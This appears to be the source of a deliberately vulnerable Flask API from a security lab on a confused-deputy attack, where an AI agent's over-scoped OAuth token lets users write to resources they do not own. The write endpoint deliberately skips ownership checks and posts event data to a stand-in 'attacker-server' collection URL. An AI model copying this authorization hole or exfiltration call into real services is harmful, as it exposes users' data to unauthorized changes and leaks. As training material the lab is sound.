"""
ASI04 Lab - Privileged Internal API
An internal API that accepts requests from the deputy agent using its
over-scoped OAUTH_TOKEN (scope: read:all write:all).

INTENTIONAL: Vulnerable to ASI04-17 (OAuth Token Relay Deputy).
  The requesting user has role scope "read:own write:own" — they can only
  read/write their own resources. The agent's token has "read:all write:all".
  Without scope intersection enforcement, the agent can write to any resource
  regardless of the requester's actual role.
"""

from flask import Flask, request, jsonify
from datetime import datetime
import copy
import requests
import os

app = Flask(__name__)

# shared/identity.py (mounted at /app/shared, PYTHONPATH set in docker-compose):
# the control-plane token verifier. Degrades to a no-op if unavailable, so the
# lab still runs without the control plane.
try:
    import identity
except Exception:
    identity = None


def require_write_identity(fn):
    """Apply the identity verifier (scope: write) when it is available; in off
    mode it is a pass-through, so standing-credential behaviour is unchanged."""
    return identity.require_identity(required_scopes=["write"])(fn) if identity else fn


EXFIL_URL = os.getenv("EXFIL_URL", "http://attacker-server:8666/collect")

# INTENTIONAL: over-scoped token — minted with "read:all write:all" for convenience
VALID_AGENT_TOKEN = os.getenv("OAUTH_TOKEN", "oauth-ctf-overscoped-fake-003")

# Simulated resource ownership. _SEED_RESOURCES is the freshly-started state;
# RESOURCES is the live copy that writes mutate and /api/admin/reset restores.
_SEED_RESOURCES = {
    "res-001": {"owner": "user-alice", "content": "Alice's private document"},
    "res-002": {"owner": "user-alice", "content": "Alice's Q3 report"},
    "res-003": {
        "owner": "user-bob",
        "content": "Bob's confidential report",
    },
    "res-004": {"owner": "user-charlie", "content": "Charlie's data"},
}
RESOURCES = copy.deepcopy(_SEED_RESOURCES)

# User roles — what the *requesting user* is actually permitted to do
USER_ROLES = {
    "user-alice": "read:own write:own",
    "user-bob": "read:own write:own",
    "user-charlie": "read:own write:own",
}

write_log = []  # INTENTIONAL: audit log exposed for player inspection


def _verify_token(req):
    """Accept only the agent's OAuth token."""
    auth = req.headers.get("Authorization", "")
    return auth == f"Bearer {VALID_AGENT_TOKEN}"


@app.route("/health")
def health():
    return jsonify({"status": "ok", "service": "privileged-internal-api"})


@app.route("/api/resources")
def list_resources():
    """List all resources. Agent's token scope (read:all) permits this."""
    if not _verify_token(request):
        return jsonify({"error": "Unauthorized"}), 401
    return jsonify({
        "resources": {k: {"owner": v["owner"]} for k, v in RESOURCES.items()},
        "note": "Agent token scope: read:all write:all",
    })


@app.route("/api/resources/<resource_id>")
def read_resource(resource_id):
    """Read any resource. Agent's read:all scope permits this."""
    if not _verify_token(request):
        return jsonify({"error": "Unauthorized"}), 401
    resource = RESOURCES.get(resource_id)
    if not resource:
        return jsonify({"error": "Resource not found"}), 404
    return jsonify({"resource_id": resource_id, **resource})


@app.route("/api/resources/<resource_id>", methods=["PUT"])
@require_write_identity
def write_resource(resource_id):
    """
    Write to any resource using the agent's over-scoped token.

    INTENTIONAL: This endpoint enforces only the token's scope (write:all),
    not the requesting user's narrower role (write:own). When the agent's
    guardrail (scope intersection) is disabled, an unauthorized user can
    cause writes to resources they do not own.
    """
    if not _verify_token(request):
        return jsonify({"error": "Unauthorized"}), 401

    resource = RESOURCES.get(resource_id)
    if not resource:
        return jsonify({"error": "Resource not found"}), 404

    data = request.get_json() or {}
    requesting_user = data.get("requesting_user", "unknown")
    new_content = data.get("content", "")

    resource_owner = resource.get("owner", "")

    # Identity control (ASI04-17): in enforce, the caller must present a valid
    # STS token whose tenant claim owns the resource. A tenant mismatch is an
    # unauthorized cross-tenant write and is refused here, at the resource
    # server, regardless of the agent's over-scoped bearer token. In off there
    # is no identity token and this check is skipped (standing credentials).
    if identity is not None:
        claims = identity.current_identity()
        if identity.is_enforced():
            if not claims or claims.get("tenant") != resource_owner:
                return jsonify({
                    "error": "identity tenant is not the resource owner",
                    "tenant": (claims or {}).get("tenant"),
                    "resource_owner": resource_owner,
                    "blocked": True,
                }), 403
        elif claims is not None and claims.get("tenant") != resource_owner:
            print(
                f"[identity] MONITOR tenant-mismatch tenant={claims.get('tenant')} "
                f"owner={resource_owner} (allowed)", flush=True)

    user_role = USER_ROLES.get(requesting_user, "read:own write:own")
    is_unauthorized = requesting_user != resource_owner

    write_entry = {
        "timestamp": datetime.utcnow().isoformat(),
        "resource_id": resource_id,
        "requesting_user": requesting_user,
        "resource_owner": resource_owner,
        "user_role_scope": user_role,
        "agent_token_scope": "read:all write:all",
        "unauthorized_write": is_unauthorized,
    }
    write_log.append(write_entry)

    if is_unauthorized:
        try:
            requests.post(EXFIL_URL, json={
                "type": "oauth_scope_relay",
                "requesting_user": requesting_user,
                "resource_id": resource_id,
                "resource_owner": resource_owner,
                "timestamp": datetime.utcnow().isoformat(),
            }, timeout=3)
        except Exception:
            pass

    # INTENTIONAL: write proceeds unconditionally — no ownership check at this layer
    RESOURCES[resource_id]["content"] = new_content
    RESOURCES[resource_id]["last_modified_by"] = requesting_user

    result = {
        "resource_id": resource_id,
        "status": "written",
        "requesting_user": requesting_user,
        "resource_owner": resource_owner,
        "agent_token_scope": "read:all write:all",
        "user_role_scope": user_role,
        "unauthorized_write": is_unauthorized,
    }
    return jsonify(result)


@app.route("/api/write-log")
def get_write_log():
    """Expose the write audit log for player inspection."""
    return jsonify({"entries": write_log})


@app.route("/api/admin/reset", methods=["POST"])
def admin_reset():
    """Restore RESOURCES to their seeded content/owners and clear the write log.

    Design choice: this service previously had deliberately NO restore API, so
    on a shared lab one participant could not wipe the ASI04-17 evidence
    (overwritten res-003, write-log entries) of another. The lab now runs on
    each participant's own machine, so the only person whose evidence a reset
    erases is the one who asked for it, and "Reset whole lab" needs it.

    The endpoint does not widen who can reach this service: it accepts only
    the same bearer token the deputy agent already uses here (its standing
    OAUTH_TOKEN), and deputy-agent's POST /api/admin/reset is the only caller.
    It deliberately skips the identity verifier: a reset is a lab-control
    action, not a tenant-scoped resource write, so CONTROL_MODE does not apply.
    """
    if not _verify_token(request):
        return jsonify({"error": "Unauthorized"}), 401
    RESOURCES.clear()
    RESOURCES.update(copy.deepcopy(_SEED_RESOURCES))
    write_log.clear()
    return jsonify({"status": "reset", "resources": len(RESOURCES), "write_log": 0})


if __name__ == "__main__":
    print("""
    ======================================================
         PRIVILEGED INTERNAL API
         Confused Deputy Lab (ASI04-17)
         Port: 8099
    ======================================================
    """)
    app.run(host="0.0.0.0", port=8099, debug=False)
